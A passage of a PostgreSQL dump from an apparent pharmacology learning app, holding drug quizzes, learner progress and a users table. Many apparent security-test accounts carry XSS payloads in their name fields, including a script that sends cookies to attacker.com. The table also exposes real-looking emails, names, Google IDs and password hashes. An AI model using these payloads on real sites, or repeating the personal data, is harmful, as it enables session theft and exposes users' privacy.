ins-opt3-b	ins-q3	Spleen red pulp and bone marrow osteoclasts	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-opt3-c	ins-q3	Small intestine brush border and colonic microbiota	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-opt3-d	ins-q3	Pulmonary alveoli and tracheal cilia	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-opt4-a	ins-q4	Rapid enzymatic proteolysis by gastric pepsin and pancreatic serine proteases (trypsin, chymotrypsin) combined with low mucosal permeability	t	As a 51-amino-acid peptide, insulin is rapidly broken down into inactive peptide fragments by luminal proteases and cannot cross the intestinal epithelial barrier due to its size and polarity.	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-opt4-b	ins-q4	Immediate volatilization in the oral cavity due to body temperature	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-opt4-c	ins-q4	Selective binding to dietary fiber resulting in total fecal precipitation	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-opt4-d	ins-q4	Inactivation by salivary amylase before reaching the pharynx	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-opt5-a	ins-q5	The 0.5-hour value represents the clinical absorption onset marker in the simulation, whereas peak clinical metabolic effect occurs at 1.5 to 3.5 hours	t	The visualizer's catalog stores tmax_hours = 0.5 as an educational onset simulation marker. In clinical practice, subcutaneous regular human insulin exhibits maximum hypoglycemic action (peak) between 1.5 and 3.5 hours post-injection.	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-opt5-b	ins-q5	The 0.5-hour value represents total elimination from human physiology	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-opt5-c	ins-q5	Clinical peak action is guaranteed to occur at exactly 30 minutes in all patients	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-opt5-d	ins-q5	The 0.5-hour value indicates that insulin acts as an oral disintegrating tablet	f	\N	t	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
opt1-a	q1	Stomach mucosa	f	\N	f	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:41:32.652084+05:30
opt1-b	q1	Liver (hepatic epimerase & CYP2C9)	t	In the liver, the stereospecific enzyme 2-arylpropionyl-CoA epimerase converts ~60% of the inactive (R)-enantiomer into the active anti-inflammatory (S)-enantiomer.	f	2026-10-16 07:03:07.382577+05:30	2026-10-16 08:58:51.552612+05:30
\.


--
-- Data for Name: quiz_questions; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.quiz_questions (id, quiz_id, question_order, question_text, created_at, updated_at) FROM stdin;
q1	quiz-ibuprofen-001	1	Which organ is primarily responsible for the first-pass metabolism and chiral inversion of orally administered Ibuprofen?	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
q2	quiz-ibuprofen-001	2	How does taking Ibuprofen after a meal influence its pharmacokinetics?	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
q3	quiz-ibuprofen-001	3	What is the primary molecular mechanism responsible for the analgesic and anti-inflammatory activity of (S)-ibuprofen?	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
q4	quiz-ibuprofen-001	4	In systemic circulation, how is Ibuprofen predominantly transported within human blood plasma?	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
q5	quiz-ibuprofen-001	5	What is the principal elimination pathway for Ibuprofen in healthy human physiology?	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-q1	quiz-amoxicillin-002	1	What is the primary bactericidal mechanism of action of Amoxicillin?	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-q2	quiz-amoxicillin-002	2	How is Amoxicillin primarily absorbed from the lumen of the proximal small intestine into enterocytes?	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-q3	quiz-amoxicillin-002	3	What is the established clinical effect of food intake on the oral bioavailability of Amoxicillin?	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-q4	quiz-amoxicillin-002	4	Through which physiological mechanism is the majority of active Amoxicillin eliminated from systemic circulation?	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amox-q5	quiz-amoxicillin-002	5	What is the primary mechanism of bacterial resistance that inactivates Amoxicillin monotherapy?	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-q1	quiz-ambroxol-003	1	What is the primary pharmacodynamic secretolytic mechanism of Ambroxol in the respiratory tract?	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-q2	quiz-ambroxol-003	2	Following oral administration of Ambroxol syrup, how does its tissue distribution profile characterize its respiratory efficacy?	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-q3	quiz-ambroxol-003	3	What are the verified clinical pharmacokinetic absorption parameters for oral Ambroxol syrup in fasting adults?	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-q4	quiz-ambroxol-003	4	Which enzymatic pathway accounts for the major hepatic first-pass metabolism of Ambroxol?	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
amb-q5	quiz-ambroxol-003	5	How are Ambroxol and its biotransformation products cleared from the human body?	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-q1	quiz-insulin-004	1	What is the initial molecular event triggered by Regular Human Insulin binding to target cells?	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-q2	quiz-insulin-004	2	Why does subcutaneously administered Regular Human Insulin exhibit an onset of 30–60 minutes rather than immediate action?	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-q3	quiz-insulin-004	3	Which two primary organs account for the physiological clearance and degradation of circulating Insulin?	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-q4	quiz-insulin-004	4	Why is Regular Human Insulin ineffective when administered via the oral gastrointestinal route?	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
ins-q5	quiz-insulin-004	5	In the visualizer catalog, tmax_hours for Regular Insulin is recorded as 0.5 hours. How does this model parameter relate to clinical pharmacodynamics?	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
\.


--
-- Data for Name: quizzes; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.quizzes (id, drug_id, title, description, pass_percentage, created_at, updated_at) FROM stdin;
quiz-amoxicillin-002	drug-amoxicillin-002	Amoxicillin Pharmacokinetics & Antibacterial Mechanism Assessment	Test your understanding of beta-lactam bactericidal activity, PEPT1 active transport, food independence, and renal clearance.	70.00	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
quiz-ambroxol-003	drug-ambroxol-003	Ambroxol Syrup Secretolytic & Pharmacokinetic Assessment	Test your understanding of respiratory surfactant stimulation, lysosomal tissue distribution, hepatic CYP3A4 metabolism, and polar renal elimination.	70.00	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
quiz-insulin-004	drug-insulin-004	Regular Human Insulin Receptor Signalling & Clearance Assessment	Test your understanding of tyrosine kinase autophosphorylation, hexamer dissociation, lack of oral bioavailability, and dual hepatic/renal clearance.	70.00	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:03:07.382577+05:30
quiz-ibuprofen-001	drug-ibuprofen-001	Ibuprofen Pharmacokinetics & Mechanism Assessment	Test your understanding of physiological transit, chiral inversion, protein binding, and food effects on Ibuprofen.	75.00	2026-10-16 07:03:07.382577+05:30	2026-10-16 07:28:39.960882+05:30
\.


--
-- Data for Name: schema_migrations; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.schema_migrations (id, name, checksum, applied_at) FROM stdin;
2	0001_initial_setup.sql	38d104ba6fb97baf4d31b4c947ad150574f8ed64c5a05c9b9daf2cb380a946c1	2026-10-15 16:14:40.676353+05:30
4	0002_core_domain_schema.sql	e93615931841fec9fb3ddeda100aec5dcd329078ef862861ae5d4b04dddf90c2	2026-10-15 16:27:03.612299+05:30
6	0003_pathway_condition_variations.sql	c997e90865459dfa07cf128bffa142f37281e7df1b54da820bc33088f8264640	2026-10-15 16:42:24.202352+05:30
29	0006_structured_educational_content.sql	326316216cee397e814e8120d97d5e1a715036ee402fece563e7204916a8179d	2026-10-15 22:53:56.913405+05:30
36	0004_quiz_and_progress_schema.sql	f881b2d341c2a0387760e6e8585101c4a4b128c7a919e7ae5f08cd24685def0d	2026-10-16 07:03:07.278472+05:30
37	0005_users_and_auth_schema.sql	26aa5c27b552fe1cff6804f2818e697f7d2757f5aaef2db7708f2ddb4a094ed1	2026-10-16 07:25:22.770736+05:30
38	0007_user_passwords_and_local_auth.sql	3e82975f56a5ff589c771a3138fa2e1effa3670a309e2153b1916747260159de	2026-10-16 07:46:59.303684+05:30
\.


--
-- Data for Name: system_metadata; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.system_metadata (key, value, updated_at) FROM stdin;
schema_version	0.0.1	2026-10-15 16:14:40.676353+05:30
\.


--
-- Data for Name: user_progress; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.user_progress (id, user_id, drug_id, completed_nodes, quiz_score, quiz_completed, last_accessed, created_at, updated_at) FROM stdin;
prog-usr-270d4d026ce0a04c-drug-ibuprofen-001	usr-270d4d026ce0a04c	drug-ibuprofen-001	{node-oral-cavity,node-stomach}	\N	f	2026-10-16 07:25:22.588329+05:30	2026-10-16 07:25:22.588329+05:30	2026-10-16 07:25:22.588329+05:30
prog-usr-5e5ae4c215e37692-drug-ibuprofen-001	usr-5e5ae4c215e37692	drug-ibuprofen-001	{node-target-sites,node-oral-cavity}	20.00	f	2026-10-30 09:16:23.086002+05:30	2026-10-21 23:18:26.727884+05:30	2026-10-30 09:16:23.114829+05:30
prog-user-test-learner-a-18-drug-ibuprofen-001	user-test-learner-a-18	drug-ibuprofen-001	{}	\N	f	2026-10-16 13:56:02.524002+05:30	2026-10-16 07:30:01.373876+05:30	2026-10-16 13:56:02.550718+05:30
prog-usr-5e5ae4c215e37692-drug-insulin-004	usr-5e5ae4c215e37692	drug-insulin-004	{}	20.00	f	2026-10-22 16:08:42.972525+05:30	2026-10-22 16:05:43.671865+05:30	2026-10-22 16:08:42.974157+05:30
prog-usr-d7308afe7dcfd65f-drug-ibuprofen-001	usr-d7308afe7dcfd65f	drug-ibuprofen-001	{}	100.00	t	2026-10-22 18:24:47.043398+05:30	2026-10-22 18:24:47.043398+05:30	2026-10-22 18:24:47.043398+05:30
prog-usr-ebf48f2199daab87-drug-ibuprofen-001	usr-ebf48f2199daab87	drug-ibuprofen-001	{}	40.00	f	2026-10-23 08:07:08.296069+05:30	2026-10-23 08:07:08.296069+05:30	2026-10-23 08:07:08.296069+05:30
prog-user-contract-learner-a-drug-ibuprofen-001	user-contract-learner-a	drug-ibuprofen-001	{node-ibu-mouth,node-ibu-stomach}	0.00	f	2026-10-23 19:42:48.9855+05:30	2026-10-16 07:29:42.923564+05:30	2026-10-23 19:42:48.987664+05:30
prog-usr-5ed7afb408b0ffda-drug-ibuprofen-001	usr-5ed7afb408b0ffda	drug-ibuprofen-001	{}	40.00	f	2026-10-23 19:49:48.277821+05:30	2026-10-23 19:49:48.277821+05:30	2026-10-23 19:49:48.277821+05:30
prog-usr-a649804d39f7a4a4-drug-ibuprofen-001	usr-a649804d39f7a4a4	drug-ibuprofen-001	{node-stomach}	40.00	f	2026-10-28 16:15:09.48486+05:30	2026-10-16 08:19:46.940393+05:30	2026-10-28 16:15:09.56901+05:30
\.


--
-- Data for Name: users; Type: TABLE DATA; Schema: public; Owner: -
--

COPY public.users (id, google_id, email, name, avatar_url, role, created_at, updated_at, password_hash) FROM stdin;
usr-ebf48f2199daab87	\N	lokeshpawar@gmail.com	lokesh pawar	\N	learner	2026-10-23 08:06:53.547162+05:30	2026-10-23 08:06:53.547162+05:30	feb525f1ea98c319f1ed11dd429c5e01:b634bf5b8709487fe62fbe1b19edca6e401c6d24b9020163754430770394702fb2bec37dc9c3565558b8b7aa8403dbc93fe537e3e66ca643cca258255939d035
test-admin-task25	g-test-admin-task25	test-admin-task25@biolumen.local	Admin User	\N	admin	2026-10-16 07:29:15.256068+05:30	2026-10-16 13:56:17.512974+05:30	\N
test-learner-task25	g-test-learner-task25	test-learner-task25@biolumen.local	Learner User	\N	learner	2026-10-16 07:29:15.256068+05:30	2026-10-16 13:56:17.513007+05:30	\N
user-contract-learner-a	google-id-contract-a	contract_a@test.local	Learner Alice	\N	learner	2026-10-16 07:29:42.579151+05:30	2026-10-23 19:42:48.093785+05:30	\N
user-contract-learner-b	google-id-contract-b	contract_b@test.local	Learner Bob	\N	learner	2026-10-16 07:29:42.579151+05:30	2026-10-23 19:42:48.099509+05:30	\N
user-contract-admin	google-id-contract-admin	contract_admin@test.local	Admin User	\N	admin	2026-10-16 07:29:42.579151+05:30	2026-10-23 19:42:48.09954+05:30	\N
usr-a649804d39f7a4a4	google-demo-admin-biolumen	admin@biolumen.org	BioLumen+Admin	https://example.com/avatar.png	admin	2026-10-16 07:25:41.941307+05:30	2026-10-16 07:50:28.446198+05:30	24be662e63dc648fd530d07ac042c170:f39ca52ec808374e451f9515a20f4983477b90b87f17642346017f48f569fa4f0f066e7ef00873fa5ed5a28e7203c74a9d1c1ee4b41202dbf75b71b41a23db62
usr-5e5ae4c215e37692	116849968803599115800	sarthaktagalpallewar4@gmail.com	Sarthak Tagalpallewar	https://lh3.googleusercontent.com/a/ACg8ocK5FNTIj5UvKuee1p4a-VouuNwM58i5ViG82J1UbfDf9a8WJA=s96-c	learner	2026-10-16 08:09:02.255437+05:30	2026-10-30 08:30:44.499594+05:30	\N
usr-57b30228929ff8dd	\N	yashwadhwani4@gmail.com	Yash Wadhwani	\N	learner	2026-10-16 12:20:52.192219+05:30	2026-10-16 12:20:52.192219+05:30	64922810c680df5c5fcce0835e286dcb:40cf9d5e74832894e1eebd519be54d9a245c986e2d6fc84fa095c90cb1c3dceef07584f24ab8412de49189e3d0b70904be13f9dd81b0381a06bc6cd3230dc98d
usr-57f1deefe1be1cf2	116043881674077700402	sarthak.tagalpallewar24@vit.edu	SARTHAK TAGALPALLEWAR	https://lh3.googleusercontent.com/a/ACg8ocIMPoFfNQinMQEa8u_KQz95HuneXFDlIv8hQ2IKbl-f5LSBtw=s96-c	learner	2026-10-16 08:23:37.603864+05:30	2026-10-16 12:23:56.611778+05:30	\N
usr-e129fe3b115b74dc	\N	sec_escalate_1792138104922@test.local	Escalation Attacker	\N	learner	2026-10-16 13:38:24.974977+05:30	2026-10-16 13:38:24.974977+05:30	fa5d36867ce4c8322dae2946c3257c96:2d7d765da5ba3de7e4a7238a38757ba20fed6028ec2a65c19c15754ac6bbee8e1d78e3f62e0136ca5ae8b492efaf77c7b1a3f9241cebb78863c70f3d76e83530
usr-22f6c5d9e73328f7	\N	sec_xss_1792138105015_2jpb@test.local	<script>alert('XSS-1')</script>	\N	learner	2026-10-16 13:38:25.063734+05:30	2026-10-16 13:38:25.063734+05:30	7b894c4495a0661e3c3f23ae20775d33:f826b497d52454e8f9ee2e35e289c1a10d3da03867fcdcae0c992065e06c7cf4344db982c2e761d97a771f85b238d9983878845a844e88b4783f9d8e8f88e086
usr-d5ca88a959598674	\N	sec_xss_1792138105065_2a11@test.local	<img src=x onerror=alert('XSS-2')>	\N	learner	2026-10-16 13:38:25.114222+05:30	2026-10-16 13:38:25.114222+05:30	4a983f2afde05bc96864962296a52576:49ee7885aec0cc8b3992770ea91681f4fa99990ef7dd24ead9c0acc824254ca7ed23c6a9b26fbddaffa1e432e4f9dfd88558eda39cb60bf8b6bf39ecab9414d5
usr-d7308afe7dcfd65f	google-demo-user	demo.learner@biolumen.org	Demo+Learner	https://example.com/avatar.png	learner	2026-10-16 07:27:16.831968+05:30	2026-10-22 18:24:46.947041+05:30	8fa5b5e531230e4cbf87a70f780c7e0b:f8015851bf2eb5253f8ca454b71fc04c1f63767ac58a1f575dbd792ea2d112f410287474fb3d9a6df91a88fa061d172a497970c11ef60fd32f9488caf9d938f1
usr-91ae91c6c87dd0ba	\N	sec_xss_1792138105115_fkor@test.local	<svg/onload=alert('XSS-3')>	\N	learner	2026-10-16 13:38:25.162381+05:30	2026-10-16 13:38:25.162381+05:30	f1ee003537ceeec71a4cb1d05fa1971d:973936933805a2c3fed7f994ec6a37fd5042ff8e1107d2bcd266613307826aaa12b6220a90a67f9d49d43aac936259ac9e83feb57aa581506e061f60bc6b486c
usr-5eaec446854937ab	\N	sec_xss_1792138105164_18vx@test.local	javascript:alert('XSS-4')	\N	learner	2026-10-16 13:38:25.215302+05:30	2026-10-16 13:38:25.215302+05:30	ead748da144ed1bdfb5df6fb09b704e4:c46e327fe0df49f17023b256f9fae2e0d88c584258fd1144dab5127a02b97576b35737d43f6a3953a630b8d060572c93093791e90b2703f20328e7db0ed32aca
usr-33bbecf8ce75898f	\N	sec_xss_1792138105216_waei@test.local	<iframe src="javascript:alert('XSS-5')"></iframe>	\N	learner	2026-10-16 13:38:25.266417+05:30	2026-10-16 13:38:25.266417+05:30	7ddf20a618616e6996a50a569c3c9dd1:bb2eab92d67405def1bf4aa19288a711e01bdf5c0e54b0bb890ec6fa1b65a6ac8e78dd9e429f66aaaffbd85ea1aed6985c2087e50e3b66c726c596691f86cce5
usr-bdb4d67d64ce6c1d	\N	sec_xss_1792138105267_hthx@test.local	"><script>document.location='http://attacker.com/steal?c='+document.cookie</script>	\N	learner	2026-10-16 13:38:25.316257+05:30	2026-10-16 13:38:25.316257+05:30	035a101f48584a0266157c05a8d181de:cab8acea0c93d41b7d927b614afc340706d2fa21993bee847ebff336e0b266e405fd75dd82deffb199a377774550ae6225cab6ae6f0278c85e1ac0c32dcd2615
usr-e1d0f4efb095fa9c	\N	sec_escalate_1792138409873@test.local	Escalation Attacker	\N	learner	2026-10-16 13:43:29.92444+05:30	2026-10-16 13:43:29.92444+05:30	a44a93a32914a0b6220054a28c340c7a:3d7386f2e080e182e5daa29c0990dc8281ba842a64c42b10a49cd53ac3eb1c8e0feca2a0b2af2055f73529a728a06c5ed43d3f4b36a6e316145e771c21216c3e
usr-3db3818fb1cd4ad9	\N	sec_xss_1792138409983_4zdx@test.local	<script>alert('XSS-1')</script>	\N	learner	2026-10-16 13:43:30.033487+05:30	2026-10-16 13:43:30.033487+05:30	fc381719770ff03e99f6c97fc394a3ef:c720ef74d5707136e0c467ef963da03eea8a81b67cb38a8705a00cc70f29916a22de2d32fda2d678f591b31d65de45b8504195061a5076b75d48d2b0918c980b
usr-998757772762b3ba	\N	sec_xss_1792138410035_42ay@test.local	<img src=x onerror=alert('XSS-2')>	\N	learner	2026-10-16 13:43:30.085311+05:30	2026-10-16 13:43:30.085311+05:30	ef8ecb9ae863d729feb799a660f9a54b:f099953cfa3b3d9384083d2f2bc5e0262e1bc5c9797177c3b8ea8964e0b587c8c7ba6a91000c952250da38eb00129227fc5ff3024f602981ec53fff360165f4d
usr-610abf9bb2d5be56	\N	sec_xss_1792138410086_p4uj@test.local	<svg/onload=alert('XSS-3')>	\N	learner	2026-10-16 13:43:30.147783+05:30	2026-10-16 13:43:30.147783+05:30	52fa610521f75d9aae6aac3e8fbcdecb:8d608ffc9159aa3840194c413a60b1fc232826493074791f8089391628013df72b919166213c6a68f2282d30cfc1aaead6785a3c25198b3122a43b73f9a31434
usr-a780fb3c6b02326d	\N	sec_xss_1792138410150_799s@test.local	javascript:alert('XSS-4')	\N	learner	2026-10-16 13:43:30.209989+05:30	2026-10-16 13:43:30.209989+05:30	b11cd0857ff8ab160aea26b353cc48bb:c912772b259d185a997519bb4d5fd8c16987ec5f675ade04c6a695e0d17f0591dd7f579fe571092580659c76075cb15a33072fe2f210890f987ce286476a34ca
usr-d77dd59dd68e7a30	\N	sec_xss_1792138410211_octu@test.local	<iframe src="javascript:alert('XSS-5')"></iframe>	\N	learner	2026-10-16 13:43:30.268591+05:30	2026-10-16 13:43:30.268591+05:30	2964fd9802032e28716ba29f0c1c1bdd:1e1576caa9f0f7f6eaa325db3dab6cd9ace5b29b2ae602aebf5da454acddbce2d94d098cbd3dab0736ab769f7d4ec942c4ac129f87676ef89af0369fa64c90d7
usr-9a1f64306aecf856	\N	sec_xss_1792138410270_j5t8@test.local	"><script>document.location='http://attacker.com/steal?c='+document.cookie</script>	\N	learner	2026-10-16 13:43:30.317976+05:30	2026-10-16 13:43:30.317976+05:30	c4ba3ee3e757bedbc353dc55b4a3e0d0:1b2ccd37c9e13e74f6c985d56b01300c1798ac9942b1dc7a17273cb0227f6d49735a03e4e55c6158d35bb481df8163caf023d239a9ae879d7496f15d2c575e9b
usr-827f508152bbee7b	\N	sec_escalate_1792670680951@test.local	Escalation Attacker	\N	learner	2026-10-22 17:34:41.06886+05:30	2026-10-22 17:34:41.06886+05:30	1273ab4a59c295e8b583bdc408faea82:da292de9f13d2137bd2b43b9bb9afd51170f34be34f4e21dadb0fcd1953bb464f9ab4a729130e3bc9ab4afc80e77371f53385173d77f432fb8498e1de7a695c7
usr-5ed7afb408b0ffda	\N	sarthakpawar4@gmail.com	Sarthak Pawar	\N	learner	2026-10-22 17:07:59.983262+05:30	2026-10-22 17:07:59.983262+05:30	94a32895b8205cae44148e1d57f9567c:6a9e12f303258e74a0adbf7142c98f8cc736e6340665d214a620b9defab9601e0df8c5664288d7b5bf8cbe00ab7342516017455708698e06c990f1ab4b470005
usr-41a178e52630a092	\N	sec_xss_1792670681160_30st@test.local	<script>alert('XSS-1')</script>	\N	learner	2026-10-22 17:34:41.286109+05:30	2026-10-22 17:34:41.286109+05:30	e881dfd52204410a1ee52cc3dadf2f8e:0723c28f0f5904e268d4ed0e6617cf4fd64736df0214ba61b9a37fdcc1483165cc87d15920db038ae30d55502cc41e8ad4cc7c14628196a41caa296d715adc02
usr-9d280c328250c0b6	\N	sec_xss_1792670681290_pcfg@test.local	<img src=x onerror=alert('XSS-2')>	\N	learner	2026-10-22 17:34:41.399982+05:30	2026-10-22 17:34:41.399982+05:30	5ba05015e3317f74c5715933042bab4c:9a974a80e915ec9ae629b9a67c14f9eb2829e34c9092351f47e1f6142e742ed71c577beef60f072295baf4113466a70720b351cb8c335c921fb9b4e73cda935c
usr-f49f22cdcfc7de0b	\N	sec_xss_1792670681402_jh6y@test.local	<svg/onload=alert('XSS-3')>	\N	learner	2026-10-22 17:34:41.515375+05:30	2026-10-22 17:34:41.515375+05:30	002ede2ecbdd76168c5a03106471a97f:a3bc8385f33bc1e48a3b1b0aac03a728d27e357189cf62d3cbcf21d051fc8844dff4027befe57c722965d16c12aea3577d630d74e90697a64b5aa872c5064e04
usr-8acf7470747d56b9	\N	sec_xss_1792670681517_vcg1@test.local	javascript:alert('XSS-4')	\N	learner	2026-10-22 17:34:41.617489+05:30	2026-10-22 17:34:41.617489+05:30	8eddf0f63c6d1b5d9815c804b6e428b1:50d1e616634ca866a64687940c923f264e40efbaa3dc67496711797c8b57af002db4780a360e6ff72e0418edeb14f1abf687f8b5659e86c927c72f044db438b3
usr-fd53b00779630a6d	\N	sec_xss_1792670681620_zc51@test.local	<iframe src="javascript:alert('XSS-5')"></iframe>	\N	learner	2026-10-22 17:34:41.723707+05:30	2026-10-22 17:34:41.723707+05:30	82dcacc8789e0ec8232f0961930485b3:3a6ecc4149f05c569945853390a27ad5abc88042774a9c4917af062121d5f33a12c802440ab1d9c6e5b48ddc3871dad40cf1bc867b0e3855661c3b9aa45e051c
usr-9511e44c62e7d3b6	\N	sec_xss_1792670681726_ny19@test.local	"><script>document.location='http://attacker.com/steal?c='+document.cookie</script>	\N	learner	2026-10-22 17:34:41.827236+05:30	2026-10-22 17:34:41.827236+05:30	4329b8b2610ca685f827b4dd2421043d:fde8a3ef5733af888ab7cc22f6888cc284c584ab52d384e8827b932a5ff60148c91ab5c746b0f6b427d27d3931a262c4378a336f880210394a883f10d2777f15
usr-40e2c449e2dc7550	\N	sec_escalate_1792672099740@test.local	Escalation Attacker	\N	learner	2026-10-22 17:58:19.86812+05:30	2026-10-22 17:58:19.86812+05:30	0a48c6064a3f26ac7469d7b9b955655e:d98f243e46795ffd09c7728d2554a18805ebe25e46443ebef16b21f5395a629ca4493923792937444101cf8a99bea8c22d32028a668f0a4f71d195a6186c9bfb
usr-c17551217dfb1241	\N	sec_xss_1792672099966_f1vz@test.local	<script>alert('XSS-1')</script>	\N	learner	2026-10-22 17:58:20.087563+05:30	2026-10-22 17:58:20.087563+05:30	278539aef1a3df26b658867234a1dc21:318e318f62e830f361f36e42155d3a0c057965c65506614e7c855b523b4655b97e8f667f29081a6e7290bc4018480a6b1178b3929348fdba3e1c6b9dcb8f4155
usr-dfa7082e37e9f977	\N	sec_xss_1792672100109_5hlu@test.local	<img src=x onerror=alert('XSS-2')>	\N	learner	2026-10-22 17:58:20.23236+05:30	2026-10-22 17:58:20.23236+05:30	fe8a6c72ca130fc578980dfb4bbd5581:d76c10dc52e7e3f1e6421568f3ad79fdf8e759ba9ae1877e52419c656f46c01de3c7e11b7603c5f580f1d424bc28884d6137226af45654863020dca4ae078f3b
usr-2711d4bb9f09ad5a	\N	sec_xss_1792672100234_4dou@test.local	<svg/onload=alert('XSS-3')>	\N	learner	2026-10-22 17:58:20.350449+05:30	2026-10-22 17:58:20.350449+05:30	fd641a078bc7545813451692e2cfbf9d:7c591b565eecba46129ab700e480c8ae6836e0ead804ace0c6005fc83636ce19be161fc0ea4fdb0f0a645cd786f22f755ab2bf379f74a5cecccc5d85eb5fad1a
usr-fad8fd2e71c08388	\N	sec_xss_1792672100353_p21g@test.local	javascript:alert('XSS-4')	\N	learner	2026-10-22 17:58:20.465985+05:30	2026-10-22 17:58:20.465985+05:30	a799ac20c06e74dad9409b9d66f21049:d99d7b771e3e2edd190715a7e082d1645f5aed5479517bf7ab008aeecb1ffd0b83d1833b39f4bd2642f59ad46b39aed45db0d57aa31cfb5154cdc0612d8a9ff8
usr-695d6c95a64cb74c	\N	sec_xss_1792672100486_xksp@test.local	<iframe src="javascript:alert('XSS-5')"></iframe>	\N	learner	2026-10-22 17:58:20.613742+05:30	2026-10-22 17:58:20.613742+05:30	b401faae134ed6d04b41eab25f31dd0b:fca97f71886eee8cbeb5dea6409e85fb507f5019690f51b2a261c61ee1a6115db9299baa41d883b332a13ef67356b47bd153ffa7243348a0ebdb561f9d72cb02
usr-f9f9c567837afa54	\N	sec_xss_1792672100634_ka0k@test.local	"><script>document.location='http://attacker.com/steal?c='+document.cookie</script>	\N	learner	2026-10-22 17:58:20.754264+05:30	2026-10-22 17:58:20.754264+05:30	0b8bcfbc76f89d1f7120f5718ec6d5ee:3329284b62374127cfbecb5a4873121743569d4cdddd1eb36368f249ab2950171714b281fac1120d2f84ddeee718bc1ac24072f919251faf9a42390f4c5c460d
usr-de15958269dd1f41	\N	sec_escalate_1792675037238@test.local	Escalation Attacker	\N	learner	2026-10-22 18:47:17.355621+05:30	2026-10-22 18:47:17.355621+05:30	2be7591e2ba975e347932fc9a607ae17:e0a468c5aad9d16232a9cbba1750a7685d4b4631fbcfc6bf1b7513810bc01405249bc009f48fca94e65b6e40bf1886b3fcb148b0edf813fdbfdaf3187e4bcc3e
usr-e997e3a4dd0488ab	\N	sec_xss_1792675037439_wvpj@test.local	<script>alert('XSS-1')</script>	\N	learner	2026-10-22 18:47:17.557244+05:30	2026-10-22 18:47:17.557244+05:30	8524d2c2025da083e73c25d59540ef6d:afa63831ff4aef84f668db5b3737fa65cad7894bbca7b23b9b6bf1875f3b860fa32ef950b98b1dedaa051a2d5dbd092c44708f01f01da8b3d21bee49618ec89f
usr-7376c97903f37ddc	\N	sec_xss_1792675037560_dbte@test.local	<img src=x onerror=alert('XSS-2')>	\N	learner	2026-10-22 18:47:17.676932+05:30	2026-10-22 18:47:17.676932+05:30	d370a6c81aa656a4aeabaa79c721a442:90b1d770150d45b912ae07c985fad4e5a42e56924458b36d41f370da92a02b064c7eea6b999c2e8fcffdc443c07b982dbfebf5194b9c426ba4d1334913d1f54b
usr-0f805f4ca9cae1fd	\N	sec_xss_1792675037681_9y26@test.local	<svg/onload=alert('XSS-3')>	\N	learner	2026-10-22 18:47:17.797666+05:30	2026-10-22 18:47:17.797666+05:30	65b7c2351869075a8f7b726bba2c164e:f5b8ea732b2204511d5786cd3bd9c8c76a832baa796d1a8a7801c6a73b5d087f3801df6985fc02530a29a40ac0c1a38d58bc9afad621259f588cc25356d3ba3d
usr-9a020ad0e8c087b9	\N	sec_xss_1792675037803_pyve@test.local	javascript:alert('XSS-4')	\N	learner	2026-10-22 18:47:17.912832+05:30	2026-10-22 18:47:17.912832+05:30	c7bc743f6d943c5d976cbd0751dc20af:1275d7d952a383a71a3d98b6d5c1dd0ca06fd189375af4c51596b1e02ca395c56ea2e14508654518b46f1acb51c9c96bf20bc71fce2c053254b7a6533811ecf7
usr-b141efed75c50b90	\N	sec_xss_1792675037924_3ozk@test.local	<iframe src="javascript:alert('XSS-5')"></iframe>	\N	learner	2026-10-22 18:47:18.040032+05:30	2026-10-22 18:47:18.040032+05:30	634428b0c31a16d247555bb61acf46c9:70cc7ebafac69672af8a9347eeb8ca6a94ba81efad5648ae5676b49147e1fae90e9e1d5742cd5f2524b680b9e1caf44ecd007efed042b4f7ac579fbf2f6bc89f
